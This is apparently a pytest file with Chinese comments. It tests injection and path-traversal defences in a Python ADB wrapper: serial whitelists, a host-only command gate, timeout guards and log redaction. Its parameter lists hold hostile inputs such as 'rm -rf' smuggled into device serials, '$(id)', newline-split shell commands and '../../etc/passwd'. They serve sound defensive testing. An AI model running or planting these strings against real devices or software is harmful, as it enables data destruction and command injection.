def test_screencap_path_requires_whitelisted_absolute_path(adb, fake_sp, value, sent):
    """截屏路径：绝对路径 + posixpath.normpath 后落在白名单目录内才放行。

    复核已实测「仅靠字符白名单挡不住 ..」，normpath 不可省：/sdcard/../../etc/hosts
    若只查前缀会被放行，normpath 后变 /etc/hosts 才被拒。
    """
    del fake_sp.calls[:]
    adb.screencapToPhone(value)

    assert (len(fake_sp.calls) == 1) is sent, "%r 的放行判定与预期不符" % value
    if not sent:
        assert "未发出请求" in adb.last_stderr


def test_screencap_relative_path_regression_is_reported(adb, fake_sp):
    """HEAD 允许相对文件名（落到 adb shell 的当前目录）；device_path 档按 §4.3 仍拒。"""
    del fake_sp.calls[:]
    assert adb.screencapToPc("shot.png") is None
    assert fake_sp.calls == []


@pytest.mark.parametrize(
    "value,sent",
    [
        ("/data/local/tmp/a.apk", True),
        ("build/app.apk", True),
        ("./out/app.apk", True),
        ("d:\\qq.apk", True),
        ("app name.apk", True),
        # 本地读取的目录穿越不是安全边界：读哪个文件由调用方决定（见 installApp docstring）
        ("../../etc/passwd", True),
        ("/etc/passwd", True),
        # 选项注入面保持不变
        ("-g", False),
        ("-r /data/a.apk", False),
        ("--force", False),
        # 空 / 纯空白无意义
        ("", False),
        ("   ", False),
    ],
)
def test_install_app_accepts_relative_local_paths_but_still_blocks_options(
    adb, fake_sp, value, sent
):
    """local_path 档：相对路径是本库主用法必须放行；以 - 开头的选项注入仍拒。

    上一轮把 installApp 归到 §7.3 的 path 档（要求绝对路径），实测
    installApp("relative/a.apk") 发出数=0，等于废掉「在项目根目录装自己构建的 APK」
    这条主路径；本轮按负责人裁决拆成 local_path（本地读）与 device_path（设备写）。
    """
    del fake_sp.calls[:]
    result = adb.installApp(value)

    assert (len(fake_sp.calls) == 1) is sent, "%r 的放行判定与预期不符" % value
    if sent:
        argv, kwargs = _last(fake_sp)
        assert kwargs["shell"] is False
        assert kwargs["timeout"] == adbutils.LONG_TIMEOUT
        assert argv == ["adb", "-s", "emulator-5554", "install", value]
        assert result == ""
    else:
        assert result == ""
        assert "参数 appFile" in adb.last_stderr


@pytest.mark.parametrize("method", ["screencapToPhone", "screencapToPc"])
@pytest.mark.parametrize(
    "value", ["a.png", "../../etc/hosts", "/data/misc/adb/adb_keys", "/etc/hosts"]
)
def test_device_path_stays_locked_even_after_local_path_relaxed(adb, fake_sp, method, value):
    """device_path 不跟随放宽：设备上的写入目标，穿越与越权路径仍一律拒绝。"""
    del fake_sp.calls[:]
    getattr(adb, method)(value)

    assert fake_sp.calls == [], "%s(%r) 不应发出" % (method, value)
    assert "参数 file_name" in adb.last_stderr


@pytest.mark.parametrize(
    "kind,value,accepted",
    [
        ("local_path", "/data/local/tmp/a.apk", True),
        ("local_path", "d:\\qq.apk", True),
        ("local_path", "build/app.apk", True),
        ("local_path", "../../etc/passwd", True),
        ("local_path", "-g", False),
        ("local_path", "-r /x.apk", False),
        ("local_path", "", False),
        ("local_path", "   ", False),
        ("device_path", "/sdcard/a.png", True),
        ("device_path", "a.png", False),
        ("package", "com.android.settings", True),
        ("package", "com.x; rm", False),
        ("component", "com.tencent.mm/.ui.LauncherUI", True),
        ("component", ".Hidden", False),
        ("host", "10.0.0.1:5555", True),
        ("host", "-p 1", False),
        ("number", "-1", True),
        ("number", "1; rm", False),
        ("text", "-1", True),
    ],
)
def test_kind_patterns_accept_and_reject_as_designed(fake_sp, kind, value, accepted):
    """kind 类型正则的正反用例（_KIND_PATTERN 的直接断言，防正则被改松/改死）。"""
    pattern = adbutils.AdbUtils._KIND_PATTERN.get(kind)
    if pattern is None:
        # text 档刻意不设正则：值已被 shlex.quote 封成单个 token，只受长度 / NUL 约束
        assert accepted is True, "%s 位不应做任何形态校验" % kind
        return
    assert bool(pattern.fullmatch(value)) is accepted


# ── 10. §7.4 / R5：设备序列号白名单 ──────────────────────────────────────────


@pytest.mark.parametrize(
    "serial,kept",
    [
        ("emulator-5554", True),
        ("192.168.1.5:5555", True),
        ("my-host:5555", True),
        ("R3CN1234ABCD", True),
        ("dev-1_x.2", True),
        ("A shell rm -rf /sdcard/x", False),
        ("-s EMU shell rm -rf /sdcard/x", False),
        ("-g", False),
        ("emu; rm -rf ~", False),
        ("bad'quote", False),
        ('bad"quote', False),
        ("emulator\n5554", False),
        ("$(id)", False),
        ("x" * 129, False),
        # 第 5 轮负责人实测点名的三种
        ("bad[serial]", False),
        ("emu 5", False),
        # 分号与 +@=, 一律移出白名单：无已知 adb 序列号用例，宁拒勿放
        ("EMU;rm", False),
        ("host,user", False),
        ("a+b", False),
        ("a@b", False),
        ("a=b", False),
    ],
)
def test_suspect_serial_blocks_the_whole_command(fake_sp, caplog, serial, kept):
    """C2 裁决：可疑序列号 = 整条命令拒绝发出，绝不降级成「不带 -s 照样发」。

    负责人实测坐实：改之前 adb_device_id="bad[serial]" / "-g" / "emu 5" 三种取值下，
    clearAppData("com.example.app") 仍发出 ['adb','shell','pm clear com.example.app']，
    多设备环境会把 pm clear 打到非预期设备上。现在这三条一律不发。
    """
    with caplog.at_level(logging.WARNING, logger=adbutils.__name__):
        u = adbutils.AdbUtils(adb_path="adb", adb_device_id=serial)
        assert u.clearAppData("com.example.app") == ""
    calls = list(fake_sp.calls)

    if kept:
        assert len(calls) == 1
        argv, kwargs = calls[0]
        assert kwargs["shell"] is False
        assert argv == ["adb", "-s", serial, "shell", "pm clear com.example.app"]
        assert "设备序列号" not in caplog.text
    else:
        assert calls == [], "%r 的命令仍被发出：%r" % (serial, [c[0] for c in calls])
        assert "设备序列号" in u.last_stderr
        assert "设备序列号" in caplog.text
        assert u.last_returncode is None


@pytest.mark.parametrize("unset", [None, "", "   ", "-s", "-s ", " -s", "-s ''"])
def test_unset_serial_is_legal_and_sends_without_dash_s(fake_sp, caplog, unset):
    """与「可疑序列号」严格区分：未设置是合法配置，命令照常发出、只是不带 -s。

    "-s" / "-s " 这类只有前缀没有本体的写法也归入未设置（等价于没填），
    而不是污染值——否则会把 HEAD 允许的合法写法一并拒掉。
    """
    with caplog.at_level(logging.WARNING, logger=adbutils.__name__):
        u = adbutils.AdbUtils(adb_path="adb", adb_device_id=unset)
        assert u.clearAppData("com.example.app") == ""
    argv, kwargs = _last(fake_sp)

    assert kwargs["shell"] is False
    assert argv == ["adb", "shell", "pm clear com.example.app"]
    assert "设备序列号" not in caplog.text
    assert "设备序列号" not in u.last_stderr


@pytest.mark.parametrize(
    "serial",
    [
        "emulator-5554",
        "-s emulator-5554",
        "A shell rm -rf /sdcard/x",
        "-s bad'quote",
        "emu; rm -rf ~",
        "-g",
        "",
        None,
        "192.168.1.5:5555",
    ],
)
def test_serial_never_produces_extra_argv(adb, fake_sp, serial):
    """M-B 的不变量：任意写入值下，要么不发命令，要么 argv 前缀恰为 ["adb","-s",单个本体]。

    正因为片段只能由白名单本体 + shlex.quote 产出，__device_argv 里的 shlex.split 才
    不可能失败，其 fail-closed 分支已被删为死代码（而不是留一个永不为真的分支假装防护）；
    __device_argv 现在唯一的 None 来自「可疑序列号」，那条路径有真实用例覆盖。
    """
    adb.adbDeviceID = serial
    calls_before = len(fake_sp.calls)
    adb.deviceState()

    if len(fake_sp.calls) == calls_before:
        # 可疑序列号：整条拒绝（见 test_suspect_serial_blocks_the_whole_command）
        assert serial != "" and serial is not None
        assert "设备序列号" in adb.last_stderr
        return
    argv, _ = _last(fake_sp)
    if argv[1:2] == ["-s"]:
        # 设备片段只占 "-s" + 一个本体两个元素，多一个就是被拆词了
        assert len(argv) == 4, "设备片段被拆成多段: %r" % (argv,)
        assert argv[0] == "adb" and argv[3] == "get-state"
    else:
        assert argv == ["adb", "get-state"]
    assert "shell" not in argv[1:] and "rm" not in argv and "-rf" not in argv


@pytest.mark.parametrize(
    "written,expected_getter,expected_serial",
    [
        ("emulator-5554", "-s emulator-5554", "emulator-5554"),
        ("-s emulator-5554", "-s emulator-5554", "emulator-5554"),
        ("  -s   emulator-5554  ", "-s emulator-5554", "emulator-5554"),
        ("other", "-s other", "other"),
    ],
)
def test_both_historical_ways_of_setting_the_device_are_equivalent(
    fake_sp, written, expected_getter, expected_serial
):
    """FR-01：HEAD 合法的「写入已拼好的片段」必须继续可用，且与写入本体等价。"""
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id=written)
    assert u.adbDeviceID == expected_getter

    u.deviceState()
    assert _last(fake_sp)[0] == ["adb", "-s", expected_serial, "get-state"]


# ── 10b. 第六批：直通口不得绕过「可疑序列号」闸门（fail-closed 到主机级白名单）──

# 可疑序列号：全部不在 _SERIAL_RE 白名单内
BLOCKING_SERIALS = ["bad[serial]", "-g", "emu 5", "EMU;rm", "A shell rm -rf /sdcard/x"]

# 需要指定设备的子命令：可疑序列号下必须拒绝发出
DEVICE_TARGETING_ARGS = [
    "shell pm clear com.x",
    "install a.apk",
    "get-state",
    "logcat -d",
    "remount",
    "wait-for-device",
    "push /etc/hosts /data/local/tmp/",
    "uninstall com.x",
    "reboot",
]

# 主机级子命令（依据：本机 adb 包 bash-completion 的 cmds_not_need_device 全集，
# 并与 man adb.1 的 COMMANDS / Scripting 分节交叉印证）：可疑序列号下仍须放行
HOST_ONLY_ARGS = [
    "devices",
    "devices -l",
    "connect 10.0.0.1:5555",
    "disconnect",
    "help",
    "version",
    "keygen /tmp/k",
    "start-server",
    "kill-server",
]


@pytest.mark.parametrize("cmd", DEVICE_TARGETING_ARGS)
@pytest.mark.parametrize("serial", BLOCKING_SERIALS)
def test_pass_through_cannot_bypass_the_suspect_serial_gate(fake_sp, caplog, serial, cmd):
    """§20① 的危害不得从直通口复活：可疑序列号 + 设备定向命令 → 发出数 0。"""
    with caplog.at_level(logging.WARNING, logger=adbutils.__name__):
        u = adbutils.AdbUtils(adb_path="adb", adb_device_id=serial)
        assert u.device_blocked is True
        assert u.adbCmd(cmd) == ""

    assert fake_sp.calls == [], "%r 经 adbCmd(%r) 仍被发出" % (serial, cmd)
    assert u.last_returncode is None
    assert "需要指定设备" in u.last_stderr
    assert "设备序列号" in caplog.text


@pytest.mark.parametrize("cmd", DEVICE_TARGETING_ARGS)
def test_pass_through_device_command_via_adb_and_shell_blocked(fake_sp, cmd):
    """另一侧对照：adb() 与 shell() 两个直通口同样不得绕过闸门。"""
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id="bad[serial]")
    del fake_sp.calls[:]

    assert u.adb(cmd) == ""
    assert u.shell(cmd) == ""
    assert fake_sp.calls == [], "adb()/shell() 绕过了闸门：%r" % ([c[0] for c in fake_sp.calls],)


@pytest.mark.parametrize("cmd", HOST_ONLY_ARGS)
@pytest.mark.parametrize("serial", BLOCKING_SERIALS)
def test_host_only_commands_still_run_with_suspect_serial(fake_sp, serial, cmd):
    """白名单不得做成一刀切：不指向具体设备的命令在可疑序列号下仍必须可用。"""
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id=serial)
    assert u.adbCmd(cmd) == ""

    argv, kwargs = _last(fake_sp)
    assert kwargs["shell"] is False
    assert argv[0] == "adb"
    assert "-s" not in argv, "主机级命令不得带上可疑的 -s：%r" % (argv,)
    assert argv[1:] == shlex.split(cmd)


# 命令词命中白名单、但**参数形状**想把设备定向塞回来的绕过尝试（F-08）
HOST_SHAPE_BYPASSES = [
    "devices -s OTHER shell x",
    "devices\nshell rm -rf /",
    "version -s OTHER shell x",
    "devices shell pm clear com.x",
    "help && shell pm clear com.x",
    "kill-server shell id",
    "devices -s emulator-5554 get-serialno",
    "connect 1.2.3.4:5555 shell id",
    "keygen /data/misc/adb/adb_keys extra",
    "devices -l -r",
    "help extra",
    "disconnect -s OTHER",
    "start-server --foreground",
]


@pytest.mark.parametrize("cmd", HOST_SHAPE_BYPASSES)
@pytest.mark.parametrize("serial", BLOCKING_SERIALS)
def test_host_whitelist_rejects_extra_device_directed_args(fake_sp, serial, cmd):
    """F-08：白名单命中不代表后续 argv 可信——形状不符（含 -s）一律不得发出。

    第六批只校验命令词，实测 adbCmd("devices -s OTHER shell x") 会带着 -s 与设备命令
    原样发出，直接违背上一条用例声明的「主机级命令不得带上可疑的 -s」不变量。
    """
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id=serial)
    del fake_sp.calls[:]

    assert u.adbCmd(cmd) == ""
    assert fake_sp.calls == [], "%r 绕过了闸门：%r" % (cmd, [c[0] for c in fake_sp.calls])
    assert u.last_returncode is None
    assert "白名单" in u.last_stderr or "需要指定设备" in u.last_stderr


@pytest.mark.parametrize(
    "cmd,allowed",
    [
        ("devices", True),
        ("devices -l", True),
        ("devices -l -l", True),
        ("devices -r", False),
        ("devices -s X", False),
        ("connect 10.0.0.1:5555", True),
        ("connect 10.0.0.1:5555 shell id", False),
        ("connect", False),
        ("disconnect", True),
        ("disconnect 10.0.0.1:5555", True),
        ("disconnect a b", False),
        ("keygen /tmp/k", True),
        ("keygen", False),
        ("keygen -x", False),
        ("help", True),
        ("help x", False),
        ("version", True),
        ("kill-server", True),
        ("kill-server x", False),
        ("start-server", True),
    ],
)
def test_host_arg_shape_table_matches_the_documented_arity(fake_sp, cmd, allowed):
    """形状表逐格复核：arity 与旗标集必须与 man adb.1 的 SYNOPSIS 一致，多一格少一格都算错。"""
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id="bad[serial]")
    del fake_sp.calls[:]
    u.adbCmd(cmd)

    assert (len(fake_sp.calls) == 1) is allowed, "%r 期望%s，实际%s" % (
        cmd,
        "放行" if allowed else "拒绝",
        "放行" if fake_sp.calls else "拒绝",
    )


def test_shape_table_membership_is_pinned_to_the_authority(fake_sp):
    """命令词集合与形状取值都必须可审计：改动必须回到 adb 权威材料重新论证。"""
    shapes = adbutils.AdbUtils._HOST_ARG_SHAPES
    assert set(shapes) == {
        "devices",
        "connect",
        "disconnect",
        "help",
        "version",
        "keygen",
        "start-server",
        "kill-server",
    }, "命令词集合变化，须按 cmds_not_need_device / man 重新论证"
    for shape in shapes.values():
        assert shape.split(":", 1)[0] in ("none", "arg", "optional", "flag"), "未登记的形状 %r" % (
            shape,
        )
    # 未登记的 kind 一律拒：把表临时改坏也不应放行（fail-closed）
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id="bad[serial]")
    assert u._AdbUtils__token_matches_kind("x", "no-such-kind") is False


@pytest.mark.parametrize(
    "cmd",
    [
        "-s evil get-state",
        "--yes-device shell id",
        "DEVICES",
        "devices;shell id",
        "   shell id",
        "",
        "'shell' pm clear com.x",
    ],
)
def test_previously_refused_pass_through_forms_stay_refused(fake_sp, cmd):
    """第六批已拒绝的形态不得因引入形状表而回退（含大小写、前导空白、分号、引号包裹）。"""
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id="bad[serial]")
    del fake_sp.calls[:]

    assert u.adbCmd(cmd) == ""
    assert fake_sp.calls == [], "%r 不应发出" % cmd


def test_getter_cannot_distinguish_unset_from_blocked(fake_sp):
    """C：getter 读回值无法区分「未设置」与「被拒」，必须靠 device_blocked 分辨。

    这条用例把该区分机制钉死：两种情况下 getter 同为 ""，但 device_blocked 分别
    False / True，且后续行为不同（未设置照常发出、被拒除主机级命令外一律不发）。
    """
    unset = adbutils.AdbUtils(adb_path="adb", adb_device_id="   ")
    blocked = adbutils.AdbUtils(adb_path="adb", adb_device_id="bad[serial]")

    assert unset.adbDeviceID == "" and blocked.adbDeviceID == ""  # getter 层面完全同值
    assert unset.device_blocked is False and blocked.device_blocked is True

    unset.shell("echo hi")
    assert len(fake_sp.calls) == 1, "未设置设备应照常发出"
    assert fake_sp.calls[-1][0] == ["adb", "shell", "echo hi"]

    del fake_sp.calls[:]
    blocked.shell("echo hi")
    assert fake_sp.calls == [], "被拒序列号下不得发出"
    assert blocked.device_blocked is True


@pytest.mark.parametrize(
    "method,expected_tail",
    [
        ("deviceList", ["devices"]),
        ("startServer", ["start-server"]),
        ("killServer", ["kill-server"]),
    ],
)
def test_library_host_level_helpers_still_run_with_suspect_serial(fake_sp, method, expected_tail):
    """本库自带的主机级便捷方法在可疑序列号下发出数必须仍为 1（第五轮已做对，不得弄丢）。"""
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id="bad[serial]")
    del fake_sp.calls[:]
    getattr(u, method)()

    assert len(fake_sp.calls) == 1, "%s 在可疑序列号下被误杀" % method
    assert fake_sp.calls[0][0] == ["adb"] + expected_tail


@pytest.mark.parametrize("unset", [None, "", "   ", "-s"])
def test_unset_serial_still_sends_everything_without_dash_s(fake_sp, unset):
    """未设置设备是合法配置：与「可疑序列号」严格区分，直通口照常发出且不带 -s。"""
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id=unset)
    assert u.device_blocked is False

    u.adbCmd("shell pm clear com.x")
    argv, _ = _last(fake_sp)
    # 通路 A 会把参数串拆成独立 argv，这是既有语义（设备侧命令串整体传递请用 shell()）
    assert argv == ["adb", "shell", "pm", "clear", "com.x"]

    u.shell("pm clear com.x")
    argv, _ = _last(fake_sp)
    assert argv == ["adb", "shell", "pm clear com.x"]

    u.installApp("build/app.apk")
    argv, _ = _last(fake_sp)
    assert argv == ["adb", "install", "build/app.apk"]


@pytest.mark.parametrize("serial", ["emulator-5554", "192.168.1.10:5555", "R3CN1234ABCD"])
def test_legal_serial_behaves_exactly_as_before_through_pass_through(fake_sp, serial):
    """合法序列号行为完全不变：直通口仍按原语义发出（adbCmd 不带 -s、adb 带 -s）。"""
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id=serial)
    assert u.device_blocked is False

    u.adbCmd("get-state")
    assert _last(fake_sp)[0] == ["adb", "get-state"]

    u.adb("get-state")
    assert _last(fake_sp)[0] == ["adb", "-s", serial, "get-state"]

    u.shell("ls")
    assert _last(fake_sp)[0] == ["adb", "-s", serial, "shell", "ls"]


def test_gate_uses_first_token_after_split_and_keeps_split_failure_priority(adb, fake_sp):
    """白名单判定基于 shlex.split 后的首 token，且畸形入参仍走既有拒绝路径。"""
    adb.adbDeviceID = "bad[serial]"

    # 引号包裹的设备命令：拆词后首 token 仍是 shell → 不得借引号绕过白名单
    del fake_sp.calls[:]
    assert adb.adbCmd("'shell' pm clear com.x") == ""
    assert fake_sp.calls == []
    assert "需要指定设备" in adb.last_stderr

    # 空参数串：没有首 token → 拒绝（而不是发出一个裸 adb）
    del fake_sp.calls[:]
    assert adb.adbCmd("") == ""
    assert fake_sp.calls == []
    assert "需要指定设备" in adb.last_stderr

    # 未闭合引号：先走 S7 的既有拒绝路径，文案与白名单拒绝可区分
    del fake_sp.calls[:]
    assert adb.adbCmd("'devices") == ""
    assert fake_sp.calls == []
    assert "未闭合引号" in adb.last_stderr
    assert "需要指定设备" not in adb.last_stderr


def test_device_blocked_property_behavior(fake_sp):
    """新增只读属性 device_blocked 的完整读写契约。"""
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id="emulator-5554")
    assert u.device_blocked is False

    u.adbDeviceID = "bad[serial]"
    assert u.device_blocked is True

    # 改回合法值 → 闸门自动解除（不是一次性粘滞标志）
    u.adbDeviceID = "emulator-5554"
    assert u.device_blocked is False
    u.shell("ls")
    assert _last(fake_sp)[0] == ["adb", "-s", "emulator-5554", "shell", "ls"]

    # 空白值属于「未设置」而非「可疑」
    u.adbDeviceID = "   "
    assert u.device_blocked is False
    u.adbDeviceID = None
    assert u.device_blocked is False

    # 只读：不得被调用方写成 True 来掩盖配置问题
    with pytest.raises(AttributeError):
        u.device_blocked = False


# ── 11. S1 + FR-01：setter 兼容两种历史写法，且往返幂等 ──────────────────────


def test_normal_values_are_not_misjudged_by_the_type_guard(adb, fake_sp):
    """类型校验不误伤常规取值（含 . - / 等合法字符）。"""
    assert adb.installApp("/data/local/tmp/a-b.apk") == ""
    assert _last(fake_sp)[0][-1] == "/data/local/tmp/a-b.apk"
    assert adb.connectDevice("10.0.0.1:5555") == ""
    assert adb.touch(0, 0) is None
    assert adb.sendText("a-b_c.d") is None


def test_call_phone_is_exempt_because_value_is_glued(adb, fake_sp):
    """callPhone 的数据与字面量 tel: 粘成同一个 token，前导 - 不可能是选项，故不拦。"""
    adb.callPhone(-1)
    argv, _ = _last(fake_sp)
    assert argv[-1] == "am start -a android.intent.action.CALL -d tel:-1"


def test_setter_cannot_inject_extra_argv(adb, fake_sp):
    """S1 仍然成立：写入注入串后不得出现游离的 shell / rm / -rf，且整条拒绝发出。"""
    adb.adbDeviceID = "A shell rm -rf /sdcard/x"
    calls_before = len(fake_sp.calls)
    assert adb.deviceState() == ""

    assert len(fake_sp.calls) == calls_before, "可疑序列号下仍发出了命令"
    assert "设备序列号" in adb.last_stderr
    assert adb.last_returncode is None


def test_getter_setter_round_trip_is_idempotent(fake_sp):
    """FR-01 的核心不变量：getter→setter 三代写回结果必须逐字节相同。"""
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id="emulator-5554")
    generations = [u.adbDeviceID]
    for _round in range(3):
        u.adbDeviceID = u.adbDeviceID
        generations.append(u.adbDeviceID)

    assert len(set(generations)) == 1, "往返出现套娃：%r" % (generations,)
    assert generations[0] == "-s emulator-5554"

    u.deviceState()
    assert _last(fake_sp)[0] == ["adb", "-s", "emulator-5554", "get-state"]


def test_setter_and_constructor_share_one_normalization_path(fake_sp):
    """构造参数与 setter 对同一取值必须产出完全相同的 getter 形态与 argv。"""
    for value in ("emulator-5554", "-s emulator-5554", "A shell rm -rf /sdcard/x", "-g", ""):
        by_ctor = adbutils.AdbUtils(adb_path="adb", adb_device_id=value)
        by_ctor.deviceState()
        ctor_getter, ctor_argv = by_ctor.adbDeviceID, _last(fake_sp)[0]

        by_setter = adbutils.AdbUtils(adb_path="adb")
        by_setter.adbDeviceID = value
        by_setter.deviceState()
        assert by_setter.adbDeviceID == ctor_getter, value
        assert _last(fake_sp)[0] == ctor_argv, value


@pytest.mark.parametrize("blank", [None, "", "   "])
def test_blank_device_id_drops_the_dash_s_fragment(blank, fake_sp):
    """None / 空串 / 纯空白都按「未设置」处理，不再出现 -s None 打到非预期设备。"""
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id=blank)
    assert u.adbDeviceID == ""
    u.deviceState()
    assert _last(fake_sp)[0] == ["adb", "get-state"]


@pytest.mark.parametrize("lone", ["-s", "-s ", " -s", "-s ''"])
def test_lone_dash_s_prefix_without_serial_is_treated_as_unset(lone, fake_sp):
    """只有 -s 前缀、没有序列号本体：等同「未设置」，且不发出一条会吞掉子命令的 -s。

    HEAD 下写入 "-s" 会拼出 `adb -s get-state ...`，adb 把 get-state 当序列号吞掉；
    剥前缀后本体为空即按未设置处理，不再发出这条会被 adb 曲解的命令。
    """
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id=lone)
    assert u.adbDeviceID == ""
    u.deviceState()
    assert _last(fake_sp)[0] == ["adb", "get-state"]


# ── 12. S2：timeout 属性不得关掉超时 ────────────────────────────────────────


def test_timeout_none_means_default_tier_not_infinite(adb, fake_sp):
    """写 None 只能回落到档位默认值，绝不允许退化成「没有超时」。"""
    adb.timeout = None
    assert adb.timeout is None

    adb.androidVersion()
    assert _last(fake_sp)[1]["timeout"] == adbutils.DEFAULT_TIMEOUT

    adb.screencapToPc("/sdcard/a.png")
    assert _last(fake_sp)[1]["timeout"] == adbutils.MEDIUM_TIMEOUT

    adb.installApp("/data/local/tmp/a.apk")
    assert _last(fake_sp)[1]["timeout"] == adbutils.LONG_TIMEOUT

    for _, kwargs in fake_sp.calls:
        assert kwargs["timeout"] is not None and kwargs["timeout"] > 0


@pytest.mark.parametrize("bad", ["abc", 0, -5, float("inf"), float("nan"), True, [], object()])
def test_invalid_timeout_is_rejected_and_old_value_kept(adb, fake_sp, bad):
    """非法超时值不生效（保留旧值）并留痕，也不会让非数值溜进 subprocess。"""
    adb.timeout = 77.0
    adb.timeout = bad
    assert adb.timeout == 77.0
    # last_stderr 描述「最近一次调用」，所以留痕要在下一次调用之前读
    assert "timeout" in adb.last_stderr

    adb.androidVersion()
    assert _last(fake_sp)[1]["timeout"] == 77.0


# ── 13. S3：非法 argv 不得把异常抛到调用方 ──────────────────────────────────


def test_nul_byte_and_non_str_argv_do_not_escape(adb, fake_sp):
    """NUL 字节与非 str 元素：桩按 CPython 的真实行为抛错，被测代码必须降级为 str。

    异常类型与文案取自本机实测（subprocess.run(["/nonexistent", "a\\x00b"]) →
    ValueError: embedded null byte；元素为 int → TypeError: expected str, bytes or
    os.PathLike object, not int），且两者都发生在 fork/exec 之前。

    NUL 走 adbCmd 直通口：类型化的参数位已在 __arg 里被 NUL 上限挡下（另一条用例覆盖），
    只有直通口能把带 NUL 的串送到 subprocess 那一层。
    """
    assert adb.adbCmd("getprop %s" % "x\x00y") == ""
    assert adb.last_returncode is None
    assert "ValueError" in adb.last_stderr

    adb.adbPath = 12345
    assert adb.deviceState() == ""
    assert "TypeError" in adb.last_stderr


@pytest.mark.parametrize(
    "method,args",
    [
        ("installApp", ("/sdcard/a\x00b.apk",)),
        ("removeApp", ("com.x\x00y",)),
        ("connectDevice", ("1.2.3.4\x00",)),
        ("sendText", ("a\x00b",)),
        ("touch", (1, 2)),
    ],
)
def test_nul_in_typed_or_text_position_is_refused_before_subprocess(adb, fake_sp, method, args):
    """含 NUL 的取值一律在 __arg 就被拒；同时覆盖 touch 这类合法数值的正常发出。"""
    del fake_sp.calls[:]
    getattr(adb, method)(*args)

    has_nul = any("\x00" in str(a) for a in args)
    assert (len(fake_sp.calls) == 0) is has_nul
    if has_nul:
        assert "NUL" in adb.last_stderr


# ── 13b. FR-02：非法 encoding 不得外泄异常（第 5 类逃逸）─────────────────────


@pytest.mark.parametrize("bad_encoding", ["ansi", "no-such-codec", "utf-八", ""])
def test_illegal_encoding_falls_back_and_never_raises(fake_sp, bad_encoding):
    """显式 encoding 非法时构造期退回 utf-8，解码不抛；空串按「未指定」处理。"""
    fake = fake_sp
    fake._result = _FakeCompleted(returncode=0, stdout=b"device\n", stderr=b"")
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id="emulator-5554", encoding=bad_encoding)

    assert u.deviceState() == "device\n"
    assert u.last_returncode == 0


def test_encoding_none_does_not_raise_on_decode(fake_sp):
    """encoding=None 在 HEAD 会让解码抛 TypeError；现在按「未指定」走平台默认。"""
    fake_sp._result = _FakeCompleted(returncode=0, stdout=b"device\n", stderr=b"")
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id="emulator-5554", encoding=None)

    assert u.deviceState() == "device\n"


def test_decoding_survives_encoding_attribute_becoming_invalid(fake_sp):
    """私有编码属性被外部改成非法值时，__decode 仍必须自行兜住（第二层防线）。"""
    fake_sp._result = _FakeCompleted(returncode=0, stdout=b"device\n", stderr=b"")
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id="emulator-5554")
    u._AdbUtils__encoding = "ansi"  # 绕过构造期校验，模拟属性被改写

    assert u.deviceState() == "device\n"


# ── 14. S5：日志脱敏 ────────────────────────────────────────────────────────

SECRET_TEXT = "Sup3rS3cretP4ss"
SECRET_TOKEN = "abc123XYZtok"
SECRET_WORD = "SECRETPASS123"


def test_debug_log_never_contains_payload_or_serial(adb, fake_sp, caplog):
    """DEBUG 路径：设备序列号掩码、设备侧命令整串以长度摘要替代。"""
    with caplog.at_level(logging.DEBUG, logger=adbutils.__name__):
        adb.sendText("%s; rm -rf ~" % SECRET_TEXT)
        adb.startWebpage("http://host/redirect?token=%s" % SECRET_TOKEN)

    assert SECRET_TEXT not in caplog.text
    assert SECRET_TOKEN not in caplog.text
    assert "emulator-5554" not in caplog.text
    assert "<cmd:input len=" in caplog.text  # 仍保留可诊断的结构
    assert "e***<len=13>" in caplog.text


@pytest.mark.parametrize(
    "entry,args",
    [
        ("adbCmd", ("%s foo" % SECRET_WORD,)),
        ("adb", ("%s get-state" % SECRET_WORD,)),
        ("shell", ("%s rm" % SECRET_WORD,)),
    ],
)
def test_pass_through_entries_leak_nothing_to_debug_log(adb, fake_sp, caplog, entry, args):
    """M-A / FR-03：两个直通口的第一个词由调用方控制，不得凭「像标识符」就进日志。"""
    with caplog.at_level(logging.DEBUG, logger=adbutils.__name__):
        getattr(adb, entry)(*args)

    assert SECRET_WORD not in caplog.text
    assert "<arg:len=13>" in caplog.text or "<cmd:? len=" in caplog.text


@pytest.mark.parametrize("entry", ["adbCmd", "adb", "shell"])
def test_pass_through_entries_leak_nothing_to_warning_log(adb, fake_sp, caplog, entry):
    """M-A / FR-03：非零退出码的 WARNING 路径同样不得带出直通口载荷。"""
    fake_sp._result = _FakeCompleted(returncode=1, stdout=b"", stderr=b"error: boom")
    with caplog.at_level(logging.WARNING, logger=adbutils.__name__):
        getattr(adb, entry)("%s x" % SECRET_WORD)

    assert SECRET_WORD not in caplog.text
    assert "退出码 1" in caplog.text


def test_device_stderr_with_serial_is_masked_in_log(adb, fake_sp, caplog):
    """M-E / FR-04：adb 自己回显的序列号（stderr 里最常见）在进日志前被掩掉。"""
    fake_sp._result = _FakeCompleted(
        returncode=1, stdout=b"", stderr=b"error: device emulator-5554 not found\n"
    )
    with caplog.at_level(logging.WARNING, logger=adbutils.__name__):
        assert adb.deviceState() == ""

    assert "emulator-5554" not in caplog.text
    assert "e***<len=13>" in caplog.text
    assert "not found" in caplog.text


def test_last_stderr_keeps_device_text_verbatim_by_design(adb, fake_sp):
    """last_stderr 保留设备原文（含 adb 回显的序列号）：它是返回值不是日志。

    序列号本就是我方配置进去的值；把它从 last_stderr 里也抹掉会让调用方失去诊断线索。
    日志路径（__brief）已单独掩码，见上一条用例。
    """
    fake_sp._result = _FakeCompleted(
        returncode=1, stdout=b"", stderr=b"error: device emulator-5554 not found\n"
    )
    adb.deviceState()
    assert "emulator-5554" in adb.last_stderr


def test_warning_log_for_nonzero_exit_is_redacted(adb, fake_sp, caplog):
    """WARNING 路径：不落载荷，但保留退出码与设备侧 stderr 以便诊断。"""
